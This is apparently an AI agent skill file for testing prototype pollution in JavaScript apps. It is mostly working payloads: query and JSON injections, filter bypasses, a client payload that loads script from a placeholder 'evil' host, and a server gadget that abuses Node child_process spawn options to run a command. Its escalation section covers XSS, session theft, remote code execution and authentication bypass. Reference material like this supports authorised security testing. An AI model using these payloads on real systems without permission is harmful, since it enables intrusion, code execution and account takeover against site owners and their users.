---
name: prototype-pollution
description: "Prototype pollution testing (client & server JS). Use when JSON/query/URL input can set __proto__ or constructor.prototype keys and reach a merge/parse sink."
metadata:
  user-invocable: "true"
---

# Prototype Pollution

## Shortcut
Inject `__proto__[x]=y` (URL/query, CSPP) or `{"__proto__":{"x":"y"}}` (JSON body, SSPP) and check whether a fresh object now has `x`. Client-side -> hunt a gadget that turns a polluted property into DOM XSS. Server-side (Node) -> use non-destructive Express probes first, then a gadget (EJS/child_process spawn options) for RCE.

## Detection
- Client: in console after the payload, `({}).x` returns your value = polluted. Then look for a sink using that prop.
- Server (Express, non-destructive):
```json
{"__proto__":{"status":510}}          # response status becomes 510
{"__proto__":{"json spaces":10}}      # JSON response gets indented
```
- False positives: setting a property only on your own object (not `Object.prototype`) isn't pollution. Confirm a brand-new `{}` inherits it.

## Payloads
Client-side (URL/query):
```
?__proto__[x]=y
#__proto__[src]=//evil/x.js&__proto__[onerror]=...
?constructor[prototype][x]=y
```
Server-side (JSON):
```json
{"__proto__":{"evilProp":"val"}}
{"constructor":{"prototype":{"evilProp":"val"}}}
```
SSPP -> RCE gadget (Node spawn options):
```json
{"__proto__":{"shell":"node","argv0":"console.log(require('child_process').execSync('id').toString())//","NODE_OPTIONS":"--require /proc/self/environ"}}
```
EJS gadget: pollute `outputFunctionName`/`escapeFunction` to inject JS into the compiled template.

## Bypasses
- `__proto__` key filtered -> use `constructor.prototype`, or `__proto__.__proto__`.
- Merge only on nested objects -> deep payload `{"a":{"__proto__":{...}}}`.

## Escalation & Impact
- CSPP -> DOM XSS (via a sink gadget) -> session theft/ATO. SSPP -> RCE (gadget), auth bypass, or DoS.
- Demonstrate: client -> `alert(document.domain)` via a real gadget; server -> `id` via a confirmed gadget.

## Tools
- [server-side-prototype-pollution (Burp)](https://github.com/portswigger/server-side-prototype-pollution), [ppmap/PPScan](https://github.com/msrkp/PPScan), gadget lists: [client-side](https://github.com/BlackFan/client-side-prototype-pollution), [server-side](https://github.com/yuske/server-side-prototype-pollution).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Prototype%20Pollution
- https://portswigger.net/web-security/prototype-pollution
